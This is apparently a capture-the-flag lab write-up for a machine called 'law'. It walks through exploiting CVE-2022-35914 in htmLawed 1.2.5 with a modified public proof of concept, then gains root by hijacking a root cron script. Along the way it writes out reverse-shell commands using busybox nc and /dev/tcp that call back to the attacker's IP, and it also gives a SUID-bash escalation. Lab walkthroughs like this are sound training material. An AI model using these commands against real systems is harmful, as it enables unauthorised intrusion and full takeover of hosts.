# law

## Initial access

Ran `autorecon` to enumerate the target:

```
sudo autorecon 192.168.207.190
```

Open ports discovered:

- **22** — SSH (OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0))
- **80** — HTTP (Apache httpd 2.4.56 ((Debian)))
  - Additional pages found:
    - `http://192.168.207.190/htmLawed_README.htm`
    - `http://192.168.207.190/htmLawed_TESTCASE.txt`

Browsed to `http://192.168.207.190` — identified as **htmLawed version 1.2.5**, an HTML sanitizer library for PHP.

Searched online for htmLawed version 1.2.5 vulnerabilities — found that it is affected by **CVE-2022-35914**, a remote code execution vulnerability. A proof-of-concept exploit script was located at [cosad3s/CVE-2022-35914-poc](https://github.com/cosad3s/CVE-2022-35914-poc).

The PoC script hardcodes a path to `htmLawedTest.php`, which was changed to target the web root instead:

```
diff CVE-2022-35914.py CVE-2022-35914_modified.py
37c37
<     uri = "/vendor/htmlawed/htmlawed/htmLawedTest.php"
---
>     uri = ""
```

Ran the modified CVE-2022-35914 exploit script and caught a reverse shell using `penelope`:

```
python3 CVE-2022-35914_modified.py -u http://192.168.207.190 -c "busybox nc 192.168.45.208 4444 -e bash"

# penelope
www-data@law:/var/www/html$ whoami
www-data
```

Retrieved the `local.txt` flag:

```
www-data@law:/var/www/html$ find / -name local.txt 2>/dev/null
/var/www/local.txt
www-data@law:/var/www/html$ cat /var/www/local.txt
9956d29f19ae7da7d4f9501108122c74
```

## Privilege escalation

Uploaded `linpeas.sh` to the target for privilege escalation enumeration. Set up a Python HTTP server on the attacker machine:

```
# Host
python3 -m http.server 9001

ip a
inet 192.168.45.208/24

# Target
www-data@law:/tmp$ cd /tmp
www-data@law:/tmp$ which wget
/usr/bin/wget

www-data@law:/tmp$ wget http://192.168.45.208:9001/linux/enum/linpeas.sh
```

Ran `linpeas.sh`:

```
www-data@law:/tmp$ chmod +x linpeas.sh
www-data@law:/tmp$ ./linpeas.sh
```

The `linpeas.sh` output did not reveal any obvious privilege escalation vectors.

Ran `pspy64` to monitor for scheduled processes. Downloaded it from the attacker HTTP server and executed:

```
www-data@law:/tmp$ wget http://192.168.45.208:9001/linux/enum/pspy64

www-data@law:/tmp$ chmod +x pspy64
www-data@law:/tmp$ ./pspy64
...
2026-12-17 06:43:01 CMD: UID=0     PID=47541  | /bin/bash /var/www/cleanup.sh
```

- `/bin/bash /var/www/cleanup.sh` is executed by `root` every minute.

Checked the script permissions:

```
www-data@law:/tmp$ ls -al /var/www/cleanup.sh
-rwxr-xr-x 1 www-data www-data 82 Aug 25  2023 /var/www/cleanup.sh
```

- Owned by `www-data` and writable by `www-data`.

Modified `/var/www/cleanup.sh` to include a reverse shell payload:

```
www-data@law:/tmp$ nano /var/www/cleanup.sh
#!/bin/bash

rm -rf /var/log/apache2/error.log
rm -rf /var/log/apache2/access.log
bash -i >& /dev/tcp/192.168.45.208/4444 0>&1
```

Caught a privileged reverse shell with `penelope`:

```
root@law:~# whoami
root
```

Retrieved the `proof.txt` flag:

```
root@law:~# cd /root
root@law:~# cat proof.txt
da252009cf3add5d5d3c93970aeb1b6f
```

### Alternative Privilege Escalation — SUID /bin/bash via cron script

The writable `/var/www/cleanup.sh` script can be used to set the SUID bit on `/bin/bash` instead of spawning a reverse shell. Replace the script with a command that sets the SUID bit on the bash binary, then wait for the root cron job to execute it. Afterward, run `/bin/bash -p` to obtain a root shell.

```
echo 'chmod +s /bin/bash' > /var/www/cleanup.sh
/bin/bash -p
```

Credit: [Júlio Henkes — Law](https://juliohenkes.github.io/writeups/law)
